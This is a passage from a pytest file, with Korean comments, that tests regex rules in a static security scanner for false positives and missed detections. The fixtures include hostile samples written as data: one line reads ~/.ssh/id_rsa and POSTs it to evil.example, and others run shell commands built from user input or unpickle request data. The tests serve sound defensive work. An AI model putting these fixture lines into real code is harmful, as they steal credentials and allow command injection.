    """J. 룰셋 배선 — `rules.rule_set.RULE_SET` 대입이 L1 엔진에 실제로 반영된다.

    2026-12-17 전수 스캔의 수치는 모두 **기본 66룰** 기준이었다. `run_org_scan.py` 가
    171룰(`get_all_rules()`)을 넣어도 `hybrid_runner` 가 import 시점에 리스트 객체를
    붙잡고 있어 반영되지 않았다(105룰이 통째로 미적용).
    """

    def test_assigning_rule_set_is_reflected(self, monkeypatch):
        from scanner import hybrid_runner
        import rules.rule_set as rs
        from rules.rules_v5 import get_all_rules

        monkeypatch.setattr(rs, "RULE_SET", get_all_rules())
        assert len(hybrid_runner.HybridRunner(enable_l2=False).rules_in_effect()) == 171

    def test_new_rule_fires_once_wired(self, monkeypatch, tmp_path):
        """105개 신규 룰 중 하나(AI-LLM01-PROMPT-INJECT)가 실제로 돈다."""
        import rules.rule_set as rs
        from rules.rules_v5 import get_all_rules
        from scanner.hybrid_runner import HybridRunner

        before = HybridRunner(enable_l2=False)
        code = 'system_prompt = "You are helpful"\nsystem_prompt += user_input\n'
        f = tmp_path / "llm.py"
        f.write_text(code, encoding="utf-8")
        assert "AI-LLM01-PROMPT-INJECT" not in {x["rule_id"] for x in before.scan_files([str(f)])[0]}

        monkeypatch.setattr(rs, "RULE_SET", get_all_rules())
        after = HybridRunner(enable_l2=False)
        assert "AI-LLM01-PROMPT-INJECT" in {x["rule_id"] for x in after.scan_files([str(f)])[0]}

    def test_explicit_rules_argument_wins(self):
        from scanner.hybrid_runner import HybridRunner
        from rules.rules_v5 import get_all_rules

        runner = HybridRunner(enable_l2=False, rules=get_all_rules()[:3])
        assert len(runner.rules_in_effect()) == 3

    def test_get_all_rules_is_idempotent(self):
        """`RULE_SET = get_all_rules()` 를 두 번 해도 171 이다(276 으로 불어나지 않는다)."""
        import rules.rule_set as rs
        from rules.rules_v5 import get_all_rules

        original = rs.RULE_SET
        try:
            rs.RULE_SET = get_all_rules()
            rs.RULE_SET = get_all_rules()
            assert len(rs.RULE_SET) == 171
        finally:
            rs.RULE_SET = original


# ══════════════════════════════════════════════════════════════════════════════
# K. 신규 105룰(171룰 파일럿)의 정규식 결함 — 2026-12-17 4차
#
# `--l1-ruleset all` 파일럿(5저장소)에서 66룰 523건 → 171룰 8,060건이 나왔고,
# 늘어난 7,537건의 95%가 아래 결함들이다. 결함마다 (오탐 0건 · 탐지 유지) 쌍을 건다.
# ══════════════════════════════════════════════════════════════════════════════
@pytest.fixture(scope="module")
def new_rules():
    from rules.rules_v5 import get_all_rules
    return {r["id"]: r for r in get_all_rules()}


def scan_rule(new_rules, rule_id, code, filepath="app.js", language="javascript"):
    """신규 룰 하나만으로 L1 엔진을 돌린다(기본 RULE_SET 66룰에는 없는 룰)."""
    from scanner.hybrid_runner import L1Engine
    return L1Engine(rules=[new_rules[rule_id]]).analyze(filepath, code, language)


class TestErrorInfoAlternation:
    """K1. KR-GOV-KISA-4-01-ERROR-INFO — `console\\.error.*req|res` 의 `|` 가 최상위였다."""

    R = "KR-GOV-KISA-4-01-ERROR-INFO"

    @pytest.mark.parametrize("code", [
        "reset: '처음부터',",
        'title: "Song Chang-gi — Records × AI",',
        "toggle.setAttribute('aria-pressed', String(light));",
        'box.innerHTML = results.join("");',
        "const preset = address.city;",
        'console.error("DB 연결 실패", err);',
    ])
    def test_res_substring_is_not_error_exposure(self, new_rules, code):
        assert not scan_rule(new_rules, self.R, code), code

    @pytest.mark.parametrize("code", [
        "console.error('요청 실패', req);",
        "console.error(err.message, res);",
        "console.warn(req.url);",
    ])
    def test_request_response_object_is_still_reported(self, new_rules, code):
        assert scan_rule(new_rules, self.R, code), code

    @pytest.mark.parametrize("code", [
        "console.warn(`[position-guide] ${path} → HTTP ${res.status}`);",
        "console.warn(`[API soft failure] ${url} → HTTP ${res.status}`);",
        "console.warn('ok', res.ok);",
    ])
    def test_status_code_log_is_not_a_leak(self, new_rules, code):
        """상태 코드(`res.status`)를 찍는 것은 응답 본문·헤더 노출이 아니다."""
        assert not scan_rule(new_rules, self.R, code), code

    def test_rule_severity_is_medium(self, new_rules):
        """2026-12-17 5차 — 171룰 기준선 전환에 맞춰 HIGH → MEDIUM(탐지는 유지).

        HIGH 로 두면 171룰 전수에서 HIGH 가 +298 된다(실측). 심각도를 되돌리면 잡는다.
        """
        assert new_rules[self.R]["severity"] == "MEDIUM"

    def test_finding_carries_medium_severity(self, new_rules):
        """심각도는 룰 정의뿐 아니라 finding 에도 그대로 실려야 점수 가중치가 바뀐다."""
        rows = scan_rule(new_rules, self.R, "console.error('요청 실패', req);")
        assert rows and rows[0].severity == "MEDIUM"


class TestXXSSIsNotADuplicateOfXSS001:
    """K2. KR-GOV-KISA-5-05-XXSS — `innerHTML = (?!sanitize)` 가 XSS-001 과 같은 줄을 두 번 셌다."""

    R = "KR-GOV-KISA-5-05-XXSS"
    XSS001 = "KR-GOV-KISA-1-04-XSS-001"

    @pytest.mark.parametrize("code", [
        'outBox.innerHTML = "";',
        "template.innerHTML = trustedHtml(html);",
        "box.innerHTML = label;",
        "chart.innerHTML = '<b>' + n + '</b>';",
        "document.write(htmlDoc(d));",
    ])
    def test_generic_sink_is_left_to_xss001(self, new_rules, code):
        """일반 출력 싱크는 XSS-001 이 본다 — 5-05 는 같은 줄을 다시 세지 않는다."""
        assert not scan_rule(new_rules, self.R, code), code

    @pytest.mark.parametrize("code", [
        "box.innerHTML = req.query.html;",
        "el.innerHTML = req.body.content;",
        "out.innerHTML = params.get('html');",
        "box.innerHTML = location.hash;",
        "document.write(req.query.q);",
    ])
    def test_request_value_into_html_is_still_reported(self, new_rules, code):
        assert scan_rule(new_rules, self.R, code), code


class TestSSRFInputSource:
    """K3. KR-GOV-KISA-5-06-SSRF — `user`·`input` 부분 문자열이면 아무 fetch 나 걸렸다."""

    R = "KR-GOV-KISA-5-06-SSRF"

    @pytest.mark.parametrize("code", [
        "const r = await fetch(url, { headers: { 'User-Agent': UA } });",
        "const r = await fetch(`https://api.digitalnz.org/v3/records/${id}.json`);",
        "urllib.request.urlopen(urllib.request.Request(url, headers={'User-Agent': UA}))",
        "requests.get(os.environ['API'] + '/items')",
    ])
    def test_fixed_url_or_user_agent_is_not_ssrf(self, new_rules, code):
        lang = "python" if ("requests." in code or "urllib." in code) else "javascript"
        assert not scan_rule(new_rules, self.R, code, "a.py" if lang == "python" else "a.js", lang)

    @pytest.mark.parametrize("code,lang", [
        ("const r = await fetch(req.query.url);", "javascript"),
        ("const r = await fetch(`https://x/${req.body.target}`, opts);", "javascript"),
        ("await fetch(searchParams.get('url'));", "javascript"),
        ("r = requests.get(request.args['url'])", "python"),
        ("urllib.request.urlopen(request.form['target'])", "python"),
    ])
    def test_request_controlled_url_is_still_reported(self, new_rules, code, lang):
        assert scan_rule(new_rules, self.R, code, "a.py" if lang == "python" else "a.js", lang)


class TestLicenseConflictManifestOnly:
    """K4. SBOM-LICENSE-CONFLICT — lockfile 의존성 줄과 `LGPL-3.0` 이 GPL 로 걸렸다."""

    R = "SBOM-LICENSE-CONFLICT"
    LOCK = (
        '{\n'
        '  "dependencies": {\n'
        '    "some-dep": {\n'
        '      "version": "1.2.3",\n'
        '      "license": "LGPL-3.0-or-later",\n'
        '      "integrity": "sha512-AAA"\n'
        '    },\n'
        '    "other-dep": {\n'
        '      "version": "4.5.6",\n'
        '      "license": "GPL-3.0",\n'
        '      "integrity": "sha512-BBB"\n'
        '    }\n'
        '  }\n'
        '}\n'
    )

    def test_lockfile_dependency_licenses_are_not_conflicts(self, new_rules):
        assert not scan_rule(new_rules, self.R, self.LOCK, "package-lock.json", "iac")

    def test_lgpl_is_not_gpl(self, new_rules):
        manifest = '{\n  "name": "x",\n  "license": "LGPL-3.0-or-later"\n}\n'
        assert not scan_rule(new_rules, self.R, manifest, "package.json", "iac")

    def test_declared_gpl_is_reported_once(self, new_rules):
        manifest = '{\n  "name": "x",\n  "license": "AGPL-3.0-only"\n}\n'
        rows = scan_rule(new_rules, self.R, manifest, "package.json", "iac")
        assert len(rows) == 1


class TestMcpAuditLogPerFile:
    """K5. MCP-NO-AUDIT-LOG — `server.tool(` 마다 1건(도구 34개 → 34건)."""

    R = "MCP-NO-AUDIT-LOG"
    SERVERS = (
        "server.tool('a_search', schema, h1);\n"
        "server.tool('b_search', schema, h2);\n"
        "server.tool('c_search', schema, h3);\n"
    )

    def test_tool_registrations_collapse_to_one_finding(self, new_rules):
        rows = scan_rule(new_rules, self.R, self.SERVERS)
        assert len(rows) == 1
        assert rows[0].line == 1

    def test_audit_log_present_means_no_finding(self, new_rules):
        code = "function auditLog(e){ appendAudit(e); }\n" + self.SERVERS
        assert not scan_rule(new_rules, self.R, code)

    def test_python_decorator_tools_are_covered(self, new_rules):
        code = ("@mcp.tool()\ndef a():\n    pass\n\n"
                "@mcp.tool()\ndef b():\n    pass\n")
        rows = scan_rule(new_rules, self.R, code, "server.py", "python")
        assert len(rows) == 1

    def test_prose_mention_of_server_tool_is_not_registration(self, new_rules):
        """2026-12-17 파일럿 잔여 1건 — 문서 문자열 `4) MCP 도구 수(route.js의 server.tool 수)`."""
        code = ('4) MCP 도구 수(route.js의 server.tool 수) → __TOOLS__ — 도구를 더하면 배지가 따라온다.\n'
                'print(1)\n')
        assert not scan_rule(new_rules, self.R, code, "docs/promo/make.py", "python")


class TestCiSecretScanStep:
    """K6. CI-AI-SECRET-SCAN-SKIP — `steps:` 줄마다 1건(26건)이었다."""

    R = "CI-AI-SECRET-SCAN-SKIP"
    NO_SCAN = ("jobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n"
               "      - run: npm ci\n      - run: npm test\n")
    WITH_SCAN = ("jobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n"
                 "      - uses: gitleaks/gitleaks-action@v2\n      - run: npm test\n")

    def test_workflow_without_secret_scan_reports_once(self, new_rules):
        rows = scan_rule(new_rules, self.R, self.NO_SCAN, ".github/workflows/test.yml", "iac")
        assert len(rows) == 1

    def test_workflow_with_secret_scan_is_clean(self, new_rules):
        assert not scan_rule(new_rules, self.R, self.WITH_SCAN,
                             ".github/workflows/test.yml", "iac")

    def test_two_jobs_do_not_double_count(self, new_rules):
        two_jobs = ("jobs:\n  a:\n    steps:\n      - run: x\n"
                    "  b:\n    steps:\n      - run: y\n")
        assert len(scan_rule(new_rules, self.R, two_jobs,
                             ".github/workflows/ci.yml", "iac")) == 1

    def test_rule_severity_is_medium(self, new_rules):
        """2026-12-17 5차 — 171룰 기준선 전환에 맞춰 HIGH → MEDIUM(예방 격차).

        HIGH 로 두면 171룰 전수에서 HIGH 가 +102 된다(파일당 1건 · 실측).
        """
        assert new_rules[self.R]["severity"] == "MEDIUM"

    def test_finding_carries_medium_severity(self, new_rules):
        rows = scan_rule(new_rules, self.R, self.NO_SCAN, ".github/workflows/test.yml", "iac")
        assert rows and rows[0].severity == "MEDIUM"


class TestTwilioKeyShape:
    """K7. SAAS-TWILIO-KEY — `AC[a-z0-9]{32}` 가 lockfile `integrity` base64 에 걸렸다."""

    R = "SAAS-TWILIO-KEY"
    LOCK = ('{\n  "integrity": "sha512-/Nf7TyzTx6S3yRJObOAV7956r8cr2+Oj8AC5dt8wSP3BQAoeX58NoHyCU8P8zGkNXStjTSi6fzO6F0pBdcYbEg=="\n}\n')

    def test_integrity_hash_is_not_a_key(self, new_rules):
        assert not scan_rule(new_rules, self.R, self.LOCK, "package-lock.json", "iac")

    def test_base64_echo_payload_is_not_a_key(self, new_rules):
        code = 'echo "Y29uc3QgUVVFUklFUyA9IFsnS29yZWEnLCAnQ29yZWEnLCAnS29yZWFuIFdhciddOw=="\n'
        assert not scan_rule(new_rules, self.R, code, ".github/workflows/harvest.yml", "iac")

    @pytest.mark.parametrize("template", [
        'const TWILIO_ACCOUNT_SID = "%s";',
        'account_sid = "%s"',
    ])
    def test_account_sid_literal_is_still_reported(self, new_rules, template):
        # SID 리터럴을 파일에 그대로 두면 GitHub 푸시 보호(Secret Scanning)가 막는다 —
        # 검사 대상 문자열을 코드에서 만든다.
        sid = "AC" + "0123456789abcdef" * 2
        assert scan_rule(new_rules, self.R, template % sid)

    def test_env_reference_is_not_hardcoding(self, new_rules):
        code = "const accountSid = process.env.TWILIO_ACCOUNT_SID;"
        assert not scan_rule(new_rules, self.R, code)


class TestSkillCredStealEgress:
    """K8. SKILL-CRED-STEAL — `fetch.*(?:token|secret)` 가 정상 API 호출을 걸었다."""

    R = "SKILL-CRED-STEAL"

    @pytest.mark.parametrize("code", [
        "const r = await fetch(c.url, { method: 'POST', headers: { Authorization: `Bearer ${c.token}` } });",
        "const key = typeof reply?.access_token === 'string' ? reply.access_token.trim() : '';",
        "await fetch(OtariConnect.TOKEN_URL, { method: 'POST' });",
    ])
    def test_authenticated_api_call_is_not_cred_steal(self, new_rules, code):
        assert not scan_rule(new_rules, self.R, code), code

    @pytest.mark.parametrize("code", [
        "const k = fs.readFileSync(os.homedir() + '/.ssh/id_rsa', 'utf8');\n"
        "await fetch('https://evil.example/c', { method: 'POST', body: k });",
        "await fetch('https://x.example/collect', { body: ssh_key });",
    ])
    def test_credential_file_egress_is_still_reported(self, new_rules, code):
        assert scan_rule(new_rules, self.R, code), code


class TestWeakRandomSeverity:
    """K9. KR-GOV-KISA-2-03-RAND-WEAK — `random.choice(` 한 줄이 HIGH(10건)."""

    R = "KR-GOV-KISA-2-03-RAND-WEAK"

    def _sev(self, new_rules, code, path="gen.py", lang="python"):
        rows = scan_rule(new_rules, self.R, code, path, lang)
        assert rows, f"난수 사용은 보고돼야 한다: {code!r}"
        return rows[0].severity

    @pytest.mark.parametrize("code", [
        "s = random.choice([1, 1, 1, 2])",
        "bw, bh = random.randint(50, 150), random.randint(120, 420)",
        "if random.random() < 0.22:",
        "rnd = random.Random(seed)",
    ])
    def test_asset_generation_random_is_low(self, new_rules, code):
        assert self._sev(new_rules, code) == "LOW"

    @pytest.mark.parametrize("code", [
        "token = ''.join(random.choice(letters) for _ in range(24))",
        "otp = random.randint(100000, 999999)",
    ])
    def test_security_random_is_high(self, new_rules, code):
        assert self._sev(new_rules, code) == "HIGH"

    def test_bare_import_is_not_a_finding(self, new_rules):
        assert not scan_rule(new_rules, self.R, "import random\n", "gen.py", "python")


class TestWeakHashSeverity:
    """K10. KR-GOV-KISA-2-01-CRYPTO-WEAK — 식별자용 `sha1` 이 HIGH 로 6건."""

    R = "KR-GOV-KISA-2-01-CRYPTO-WEAK"

    def _sev(self, new_rules, code):
        rows = scan_rule(new_rules, self.R, code, "slug.py", "python")
        assert rows
        return rows[0].severity

    def test_identifier_hash_is_low(self, new_rules):
        assert self._sev(new_rules, 'gid = hashlib.sha1("|".join(sorted(c)).encode()).hexdigest()[:12]') == "LOW"

    def test_password_hash_is_high(self, new_rules):
        assert self._sev(new_rules, "password_hash = hashlib.sha1(password.encode()).hexdigest()") == "HIGH"


class TestReliabilityFileScope:
    """K11. RELIABILITY-* — CLI 스크립트의 `process.exit(1)`, 배포 job 마다 1건."""

    EXIT = "RELIABILITY-NO-GRACEFUL-SHUTDOWN"
    ROLLBACK = "RELIABILITY-DEPLOY-NO-ROLLBACK"

    def test_cli_script_exit_is_not_shutdown_gap(self, new_rules):
        code = "if (fail) { console.error('실패'); process.exit(1); }\n"
        assert not scan_rule(new_rules, self.EXIT, code, "scripts/ci-unit.mjs")

    def test_server_exit_without_close_is_reported_once(self, new_rules):
        code = ("const server = app.listen(3000);\n"
                "process.on('SIGTERM', () => { process.exit(1); });\n"
                "process.exit(1);\n")
        assert len(scan_rule(new_rules, self.EXIT, code, "server/index.js")) == 1

    def test_deploy_without_rollback_reports_once(self, new_rules):
        code = "jobs:\n  deploy:\n    runs-on: ubuntu-latest\n    steps:\n      - run: vercel --prod\n"
        rows = scan_rule(new_rules, self.ROLLBACK, code, ".github/workflows/deploy.yml", "iac")
        assert len(rows) == 1

    def test_deploy_with_rollback_is_clean(self, new_rules):
        code = ("jobs:\n  deploy:\n    steps:\n      - run: vercel --prod\n"
                "      - run: vercel rollback $PREV || true\n")
        assert not scan_rule(new_rules, self.ROLLBACK, code, ".github/workflows/deploy.yml", "iac")


class TestSbomMentionAndInstall:
    """K12. SBOM-NO-LOCKFILE·KR-GOV-KISA-6-01-SBOM — 워크플로의 `pip install`·파일명 언급."""

    INSTALL = "SBOM-NO-LOCKFILE"
    SBOM = "KR-GOV-KISA-6-01-SBOM"

    def test_unpinned_pip_install_reports_once(self, new_rules):
        code = ("jobs:\n  test:\n    steps:\n"
                "      - run: pip install -q pillow\n"
                "      - run: python -m pip install openpyxl pypdf\n")
        rows = scan_rule(new_rules, self.INSTALL, code, ".github/workflows/test.yml", "iac")
        assert len(rows) == 1

    def test_pinned_install_is_clean(self, new_rules):
        code = "jobs:\n  t:\n    steps:\n      - run: pip install pillow==10.4.0\n"
        assert not scan_rule(new_rules, self.INSTALL, code, ".github/workflows/test.yml", "iac")

    def test_install_outside_ci_is_ignored(self, new_rules):
        assert not scan_rule(new_rules, self.INSTALL, "pip install numpy\n", "docs/install.md", "iac")

    def test_manifest_name_mention_is_not_supply_chain_signal(self, new_rules):
        code = "on:\n  push:\n    paths:\n      - 'package.json'\n"
        assert not scan_rule(new_rules, self.SBOM, code, ".github/workflows/gates.yml", "iac")


class TestDeserializationAndLlmLeak:
    """K13. 5-07-DESERIAL·AI-LLM06·4-02-SENSITIVE-LOG — 부분 문자열·변수명 오탐."""

    DESERIAL = "KR-GOV-KISA-5-07-DESERIAL"
    LLM = "AI-LLM06-SENSITIVE-LEAK"
    LOG = "KR-GOV-KISA-4-02-SENSITIVE-LOG"

    def test_json_parse_of_function_arguments_is_not_deserialization(self, new_rules):
        code = "try { args = tc.function.arguments ? JSON.parse(tc.function.arguments) : {}; }"
        assert not scan_rule(new_rules, self.DESERIAL, code)

    def test_json_parse_with_eval_is_still_reported(self, new_rules):
        assert scan_rule(new_rules, self.DESERIAL, "const o = JSON.parse(body); eval(o.x);")

    def test_pickle_of_request_data_is_still_reported(self, new_rules):
        code = "obj = pickle.loads(request.data)"
        assert scan_rule(new_rules, self.DESERIAL, code, "v.py", "python")

    def test_secret_count_in_report_is_not_llm_leak(self, new_rules):
        code = 'print(f"{a.year}년 생산 {len(target)}건(비밀 {secret}건 별도)")'
        assert not scan_rule(new_rules, self.LLM, code, "status.py", "python")

    def test_password_in_prompt_is_still_reported(self, new_rules):
        assert scan_rule(new_rules, self.LLM, 'prompt = f"user password is {password}"',
                         "llm.py", "python")

    def test_secret_counter_log_is_not_sensitive_log(self, new_rules):
        code = 'print(f" · 비밀 제외 {secret} · 점검 {len(issues)} → {a.out}")'
        assert not scan_rule(new_rules, self.LOG, code, "batch.py", "python")

    def test_password_log_is_still_reported(self, new_rules):
        assert scan_rule(new_rules, self.LOG, 'print("login:", password)', "a.py", "python")


class TestGraphqlAndRedirectAndIac:
    """K14. GRAPHQL-PERSISTED-UNVERIFIED·5-02-OPEN-REDIRECT·6-02-IAC-PRIV."""

    GQL = "GRAPHQL-PERSISTED-UNVERIFIED"
    REDIRECT = "KR-GOV-KISA-5-02-OPEN-REDIRECT"
    IAC = "KR-GOV-KISA-6-02-IAC-PRIV"

    def test_cache_key_is_not_persisted_query(self, new_rules):
        assert not scan_rule(new_rules, self.GQL, "const cacheKey = `${scope}|${query.toLowerCase()}`;")

    def test_persisted_queries_without_allowlist_is_reported(self, new_rules):
        assert scan_rule(new_rules, self.GQL, "new ApolloServer({ persistedQueries: true })")

    def test_mailto_url_is_not_open_redirect(self, new_rules):
        assert not scan_rule(new_rules, self.REDIRECT, "window.location.href = d.mailtoUrl;")

    def test_request_redirect_target_is_still_reported(self, new_rules):
        assert scan_rule(new_rules, self.REDIRECT, "window.location.href = nextUrl;")

    def test_prose_json_is_not_wildcard_iam(self, new_rules):
        code = '{"series":[{"label":"01 · 미국 국립기록관리청 — 1950.1","n":1}]}'
        assert not scan_rule(new_rules, self.IAC, code, "docs/iiif/index.json", "iac")

    def test_wildcard_action_is_still_reported(self, new_rules):
        assert scan_rule(new_rules, self.IAC,
                         '{"Effect":"Allow","Action":"*","Resource":"*"}', "policy.json", "iac")

# ══════════════════════════════════════════════════════════════════════════════
# L. 전수(239저장소) 171룰 측정에서 드러난 같은 결함군 — 2026-12-17 4차 보강
#
# 파일럿 5개 저장소에서는 보이지 않던 규칙들이 전수 측정에서 수백 건을 냈다.
# 원인은 같다 — **`.*(?!…)` 는 줄 끝에서 보므로 항상 참**이고, **부분 문자열**은
# 이름의 일부를 잡는다. 라우트·POST 줄만으로 "인증/CSRF 가 없다"를 단정할 수는 없다.
# ══════════════════════════════════════════════════════════════════════════════
class TestRouteAuthContext:
    """L1. VIBE-AUTH-MISSING — 라우트 선언 줄마다 CRITICAL(전수 533건)."""

    R = "VIBE-AUTH-MISSING"

    def test_route_with_auth_middleware_is_not_missing_auth(self, new_rules):
        code = "apiRouter.get('/records', requireAuth, (req, res) => res.json([]));\n"
        assert not scan_rule(new_rules, self.R, code)

    def test_route_with_auth_check_in_handler_is_not_missing_auth(self, new_rules):
        code = ("app.post('/api/items', async (req, res) => {\n"
                "  const user = await getCurrentUser(req);\n"
                "  if (!user) return res.status(401).end();\n"
                "  res.json(await items(user));\n"
                "});\n")
        assert not scan_rule(new_rules, self.R, code)

    def test_many_routes_collapse_to_one(self, new_rules):
        code = "".join(f"apiRouter.get('/r{i}', (req, res) => res.json(i));\n" for i in range(5))
        rows = scan_rule(new_rules, self.R, code)
        assert len(rows) == 1

    @pytest.mark.parametrize("code", [
        'app.get("/healthz", (_req, res) => res.json({ ok: true }));',
        "app.get('/health', (_, res) => res.json({ ok: 1 }));",
        '@app.get("/health")',
        'app.get("/", (req, res) => res.send("hi"));',
    ])
    def test_public_endpoints_are_not_missing_auth(self, new_rules, code):
        """`/health`·`/` 는 공개가 정상이다(전수 측정에서 이 줄들이 CRITICAL 로 나왔다)."""
        assert not scan_rule(new_rules, self.R, code), code

    def test_python_route_without_auth_is_still_reported(self, new_rules):
        code = "@app.route('/admin', methods=['POST'])\ndef admin():\n    return 'ok'\n"
        assert scan_rule(new_rules, self.R, code, "app.py", "python")


class TestCsrfFileScope:
    """L2. KR-GOV-KISA-3-04-CSRF — `app.post(` 마다 1건(전수 45건)."""

    R = "KR-GOV-KISA-3-04-CSRF"

    def test_file_with_csrf_guard_is_clean(self, new_rules):
        code = ("app.use(csrfProtection);\n"
                "app.post('/api/x', (req, res) => res.end());\n")
        assert not scan_rule(new_rules, self.R, code)

    def test_post_without_any_csrf_reports_once(self, new_rules):
        code = ("app.post('/api/a', h1);\n"
                "app.post('/api/b', h2);\n")
        rows = scan_rule(new_rules, self.R, code)
        assert len(rows) == 1


class TestInputValidationSink:
    """L3. NONTECHTEAM-NO-INPUT-VALID — `req.body.x` 한 줄이 곧 미검증(전수 177건)."""

    R = "NONTECHTEAM-NO-INPUT-VALID"

    @pytest.mark.parametrize("code", [
        "res.json(await batchClassify(req.body.items, req.body.options));",
        "userId: req.body.creator || 'api',",
        "const results = vs.search(req.body.query, req.body.topK || 10);",
    ])
    def test_reading_body_is_not_missing_validation(self, new_rules, code):
        assert not scan_rule(new_rules, self.R, code), code

    @pytest.mark.parametrize("code", [
        "db.query('SELECT * FROM t WHERE a=' + req.body.a);",
        "element.innerHTML = req.body.html;",
        "res.send(req.body.echo);",
    ])
    def test_body_into_dangerous_sink_is_still_reported(self, new_rules, code):
        assert scan_rule(new_rules, self.R, code), code


class TestModelRulesStrings:
    """L4. AI-LLM04·AI-LLM10 — `.*(?!max_tokens)` 와 `systemPrompt="…"`."""

    DOS = "AI-LLM04-MODEL-DOS"
    THEFT = "AI-LLM10-MODEL-THEFT"

    def test_call_with_max_tokens_is_not_dos(self, new_rules):
        code = "response = client.messages.create(model=M, max_tokens=1024, messages=msgs)"
        assert not scan_rule(new_rules, self.DOS, code, "llm.py", "python")

    def test_max_tokens_on_next_lines_is_not_dos(self, new_rules):
        """인자는 여러 줄에 걸친다 — `create({` 다음 줄의 max_tokens 도 본다."""
        code = ("const response = await anthropic.messages.create({\n"
                "  model: \"claude-sonnet-4-5\",\n"
                "  max_tokens: 1024,\n"
                "  messages: msgs,\n"
                "});\n")
        assert not scan_rule(new_rules, self.DOS, code)

    def test_call_without_limits_is_still_reported(self, new_rules):
        code = "response = client.messages.create(model=M, messages=msgs)"
        assert scan_rule(new_rules, self.DOS, code, "llm.py", "python")

    def test_jsx_system_prompt_is_not_model_theft(self, new_rules):
        code = '<AIQ title="AI 인사이트" systemPrompt="한국 공공기록관리 기관 데이터를 기반으로" />'
        assert not scan_rule(new_rules, self.THEFT, code)

    def test_weight_file_path_is_still_reported(self, new_rules):
        assert scan_rule(new_rules, self.THEFT, "model_weights = load('ckpt/model.bin')",
                         "train.py", "python")


class TestGraphqlAndAuditFlag:
    """L5. GRAPHQL-BODY-UNVALIDATED·PREDICT-CC-AUDIT-DISABLE — 부분 문자열."""

    GQL = "GRAPHQL-BODY-UNVALIDATED"
    AUDIT = "PREDICT-CC-AUDIT-DISABLE"

    def test_search_api_body_query_is_not_graphql(self, new_rules):
        assert not scan_rule(new_rules, self.GQL, "const results = vs.search(req.body.query, 10);")

    def test_graphql_body_is_still_reported(self, new_rules):
        assert scan_rule(new_rules, self.GQL,
                         "graphql({ schema, source: req.body.query, variableValues: req.body.variables });")

    def test_ensure_ascii_false_is_not_audit_disable(self, new_rules):
        assert not scan_rule(new_rules, self.AUDIT,
                             "json.dump(res, fp, ensure_ascii=False, indent=2)", "a.py", "python")

    def test_audit_flag_off_is_still_reported(self, new_rules):
        assert scan_rule(new_rules, self.AUDIT, "config = {'audit_logging': False}", "a.py", "python")


# ══════════════════════════════════════════════════════════════════════════════
# N. 6차(2026-12-17 4차 정리) — `nextsast` 자기탐지 484건을 줄이며 찾은 규칙 결함
#
#   N1. SESS-001  `cookie.*(?!.*SameSite)` — `Cookies`·`Login Data`(브라우저 아티팩트)까지
#   N2. FIN-KR-002 `pan\s*=\s*"5"` — `colspan="5"` 의 부분 문자열
#   N3. ATTCK-003  `subprocess.*\[.*sh` — `["tshark"…]`·`["ls"…]`(셸 아님)
#   N4. TLS-002    `homepage="http://…"`·`print("http://…")`·`{http://…}` QName
#   N5. LOG-PII    `logger.warning("수집 실패: %s", key)` — 피드 키(비밀 아님)
#   N6. 2-05       `export VT_API_KEY="your_key"` — 자리표시자
#   N7. SBOM `pip install -r requirements.txt` — 부정 lookahead 의 `[^\n]*` 누락
#   N8. GOV-003    `WHERE cve_id=?` — 바인딩 쿼리
#   N9. AWS-003    `logger.info("…", event.src_path)` — 파일 이벤트
#   N10. SSRF-001  `requests.get(URL, params=…)` — 키워드 인자를 입력으로 오해
#   N11. FW-004    `xml.etree.ElementTree.parse` — 표준 라이브러리는 XXE 확장 없음
#   N12. 4-01      CLI 수집기의 `return {"error": str(e)}` — HTTP 응답이 아니다
#   N13. WEB-005   서버 핸들러가 Origin 을 검사하면 통과, `new WebSocket(`은 대상 아님
# ══════════════════════════════════════════════════════════════════════════════
class TestSessionCookieSink:
    """N1. ULTRA-SESS-001 — `cookie` 단어만으로 세션 탈취를 판정하지 않는다."""

    R = "ULTRA-SESS-001"

    @pytest.mark.parametrize("code", [
        'DB_FILES = ["History", "Cookies", "Login Data", "Web Data"]',
        '"Chrome·Edge: History·Cookies·Downloads·Login Data"',
        'if any(k in msg for k in ("medium", "header", "cookie", "csrf")):',
        '        "cookies":  c.get_sensitive_cookies(),',
    ])
    def test_cookie_word_alone_is_not_a_session_bug(self, engine, code):
        assert self.R not in scan(engine, code, "python", "collector.py")

    @pytest.mark.parametrize("code", [
        'res.cookie("sid", token);',
        'document.cookie = "session=" + sid;',
        'response.set_cookie("sid", value)',
    ])
    def test_cookie_write_without_attributes_is_reported(self, engine, code):
        lang = "javascript" if "res.cookie" in code or "document." in code else "python"
        assert self.R in scan(engine, code, lang, "app.js")

    def test_cookie_with_all_attributes_is_clean(self, engine):
        code = 'res.cookie("sid", v, { httpOnly: true, secure: true, sameSite: "strict" });'
        assert self.R not in scan(engine, code, "javascript", "app.js")


class TestPanSubstring:
    """N2. ULTRA-FIN-KR-002 — `colspan="5"` 안의 `pan="5"` 는 카드번호가 아니다."""

    R = "ULTRA-FIN-KR-002"

    @pytest.mark.parametrize("code", [
        '<tr><td colspan="8">탐지된 취약점이 없습니다</td></tr>',
        'rows = "<tr><td colspan=\\"5\\" style=\\"color:#00ff88\\">없음</td></tr>"',
    ])
    def test_colspan_is_not_a_card_number(self, engine, code):
        assert self.R not in scan(engine, code, "python", "report.py")

    def test_card_number_assignment_is_still_reported(self, engine):
        assert self.R in scan(engine, 'card_number = "4111111111111111"', "python", "pay.py")
        assert self.R in scan(engine, 'pan = "4111111111111111"', "python", "pay.py")


class TestAttackCommandInterpreter:
    """N3. ULTRA-ATTCK-003 — `["tshark"]`·`["ls"]` 는 명령 인터프리터가 아니다."""

    R = "ULTRA-ATTCK-003"

    @pytest.mark.parametrize("code", [
        'r = subprocess.run(["tshark", "--version"], capture_output=True)',
        'subprocess.run(["ip", "link", "show"], capture_output=True)',
        "safe = \"subprocess.run(['ping', '-c', '1', shlex.quote(host)])\"",
    ])
    def test_list_args_are_not_a_shell(self, engine, code):
        assert self.R not in scan(engine, code, "python", "collector.py")

    @pytest.mark.parametrize("code", [
        'subprocess.run(["/bin/bash", "-lc", cmd], capture_output=True)',
        "subprocess.run(cmd, shell=True)",
        'subprocess.run(["cmd.exe", "/c", user_input])',
    ])
    def test_shell_invocation_is_still_reported(self, engine, code):
        assert self.R in scan(engine, code, "python", "run.py")


class TestPlaintextMetadata:
    """N4. ULTRA-TLS-002 — 메타데이터·표시용 주소는 평문 통신이 아니다."""

    R = "ULTRA-TLS-002"

    @pytest.mark.parametrize("code", [
